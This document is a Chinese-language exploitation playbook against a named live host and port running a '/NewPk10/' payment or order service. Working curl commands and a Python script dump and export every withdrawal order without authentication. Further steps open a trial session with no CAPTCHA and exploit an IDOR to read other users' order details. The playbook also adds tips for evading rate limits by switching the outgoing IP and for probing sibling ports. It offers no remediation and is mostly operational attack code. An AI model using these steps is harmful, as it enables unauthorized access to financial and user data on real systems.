# NewPk10 Bankcontrol channelC.Aspx 未授权挂单导出 + GetOrderData 对象级 IDOR

## 前置条件
- 目标 <HOST>:<PORT> 的 /NewPk10/ 可达（https，多为自签/IP 证书 → curl -k）
- 无需任何凭据即可打列表；IDOR 详情仅需一个零验证码试玩会话（Cid + 同一 UA）
- 请求间隔 ≥3s，UA 全程逐字节一致（会话 = Cid + UA 双因子）

```bash
HOST=103.240.143.26
PORT=8123
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
BASE="https://$HOST:$PORT/NewPk10"
```

## 步骤 1：匿名读全站提款挂单列表（无需 Cid/Cookie）
```bash
curl -k -s -A "$UA" "$BASE/Bankcontrol%20channelC.Aspx?ac=GetOrderList" | python3 -m json.tool | head -40
# 判据：{"code":200,"message":"success","data":{"total":N,"maxPage":M,"lists":[{...}]}}
# 单行字段：id / typeId / userName(掩码) / amount 挂单额 / paidAmount 已付 / lockAmount 锁定
#          / turnover 成交量 / successRate 成功率 / confirmAvg 平均确认秒 / sellerOnline 在线时间 / created
```

## 步骤 2：翻页导出全部订单（去重 + 统计规模）
```bash
python3 - <<'PY'
import json,ssl,urllib.request
HOST,PORT="103.240.143.26",8123
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def get(url):
    r=urllib.request.Request(url,headers={"User-Agent":UA})
    return <REDACTED>(urllib.request.urlopen(r,context=ctx,timeout=20).read())
base=f"https://{HOST}:{PORT}/NewPk10/Bankcontrol%20channelC.Aspx?ac=GetOrderList"
rows={}
d=get(base); mp=d["data"]["maxPage"]
for p in range(1,mp+1):
    for it in get(f"{base}&toPage={p}")["data"]["lists"]:
        rows[it["id"]]=it
print("total declared",d["data"]["total"],"unique",len(rows),"pages",mp)
print("sum amount",round(sum(float(r["amount"]) for r in rows.values()),1),
      "paid",round(sum(float(r.get("paidAmount") or 0) for r in rows.values()),1),
      "members",len({r["userName"] for r in rows.values()}))
PY
```

## 步骤 3：零验证码开试玩会话（IDOR 的登录态前提）
```bash
curl -k -s -A "$UA" "$BASE/Api.Aspx?ac=UserRegisterTest&pass=Tst123456"
# {"Status":0,"UserId":<USERID>,"Cid":"<REDACTED>"}
```

## 步骤 4：对象级 IDOR —— 用自有会话读他人挂单详情
```bash
CID='<REDACTED>'                      # 步骤3 拿到的 Cid
ORDER=<上一步导出的他人 orderId>
curl -k -s -A "$UA" "$BASE/Bankcontrol%20channelC.Aspx?ac=GetOrderData&orderId=$ORDER&Cid=$CID"
# 200 {"code":200,"message":"success","data":{"id":"<ORDER>","userName":"...","amount":368,
#      "paidAmount":0,"lockAmount":0,"detachable":false,"saleLimit":368,"turnover":264,
#      "successRate":85.16,"confirmAvg":10.192,"sellerOnline":"...","created":"..."}}
# 负控（不带 Cid）：-> {"Code":403,"Status":1,"Message":"您尚未登录,请先登录!"}
```

## 步骤 5：配套未鉴权读（顺带情报）
```bash
curl -k -s -A "$UA" "$BASE/Api.Aspx?ac=GetServiceList"   # [{"ServerId":879,"Nick":"客服-*","UpTime":"..."}]
curl -k -s -A "$UA" "$BASE/Api.Aspx?ac=GetPaymentList"   # [{TypeId,Title,Enable,MaxLimit,Review,...}]
```

## 判据汇总
| 观测 | 结论 |
|---|---|
| 匿名 GetOrderList 200 + total>0 + lists 非空 | 未授权资金读成立 |
| 匿名 toPage 有效、逐页 total 一致 | 可全量导出（非单页假象） |
| 多端口同路径匿名均 200 且首行 id/金额一致 | 同后端挂单表多入口暴露 |
| 匿名 GetOrderData 403「您尚未登录」 | 只校验登录态 |
| 试玩 Cid + 他人 orderId → 200 他人数据 | 对象级 IDOR 成立 |

## 常见失败原因
1. `channelC.Aspx` 里的空格未编码 → 404；必须 `%20`（或整体加引号让 curl 自行处理）
2. GetOrderData 一直 403 → 没带 Cid、或 UA 与开号时不一致（会话双因子）
3. 参数名写成 `Id`/`id`/`orderid` → 被当无参处理，返回 403 或空
4. 429/连接重置 → 降低频率（≥3s）、换出口 IP
5. 端口串门：同 IP 多品牌多端口，8123/8169/8443 可能共享同一后端库，逐端口试

## 边界
全程只读：未调用 CreateDeposit / ConfirmDeposit / CancelDeposit / CancelOrder / SendMessage 等任何资金写方法。资金读面到此为止。